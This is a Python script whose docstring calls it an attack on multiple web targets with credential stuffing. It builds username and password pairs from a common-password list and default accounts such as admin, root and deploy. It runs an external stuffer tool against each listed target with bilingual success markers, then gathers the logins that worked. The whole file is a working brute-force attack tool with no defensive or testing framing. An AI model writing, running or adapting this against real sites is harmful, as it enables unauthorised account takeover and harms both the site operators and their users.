#!/usr/bin/env python3
"""Attack multiple web targets with credential stuffing"""

import subprocess
import json
import os
from pathlib import Path

# Load targets
with open('web_targets.txt', 'r') as f:
    targets = [line.strip() for line in f if line.strip() and not line.startswith('#')]

# Load credentials
with open('common_passwords.txt', 'r') as f:
    passwords = [line.strip() for line in f if line.strip()]

# Create credentials file (user:password format)
creds = []
users = ['admin', 'root', 'user', 'test', 'deploy', 'finlab', 'gateway']
for user in users:
    for pw in passwords[:50]:  # Limit to 50 passwords per user
        creds.append(f"{user}:{pw}")

with open('web_creds.txt', 'w') as f:
    f.write('\n'.join(creds))

print(f"Testing {len(targets)} targets with {len(creds)} credentials")

# Attack each target
all_results = {'successful': [], 'failed': [], 'targets_tested': len(targets)}

for target in targets:
    print(f"\n{'='*60}")
    print(f"Attacking: {target}")
    print('='*60)
    
    result = subprocess.run([
        'python', '../stuffer.py',
        '--target', target,
        '--creds', 'web_creds.txt',
        '--username-field', 'username',
        '--password-field', 'password',
        '--success-indicators', 'welcome,login successful,logged in,dashboard,欢迎，登录成功，欢迎使用',
        '--failure-indicators', 'incorrect,invalid,wrong,failed,错误，无效，失败',
        '--delay', '0.1',
        '-w', '10',
        '-o', f'results_{target.split(":")[-1]}.json'
    ], capture_output=True, text=True)
    
    # Check for success
    output_file = f'results_{target.split(":")[-1]}.json'
    if os.path.exists(output_file):
        with open(output_file, 'r') as f:
            try:
                data = json.load(f)
                if data.get('statistics', {}).get('successful', 0) > 0:
                    all_results['successful'].append({
                        'target': target,
                        'results': data.get('results', [])
                    })
                    print(f"✓ SUCCESS found on {target}")
            except:
                pass

# Save summary
with open('web_attack_summary.json', 'w') as f:
    json.dump(all_results, f, indent=2)

print(f"\n{'='*60}")
print("SUMMARY")
print('='*60)
print(f"Targets tested: {all_results['targets_tested']}")
print(f"Successful: {len(all_results['successful'])}")
print(f"Results saved to web_attack_summary.json")
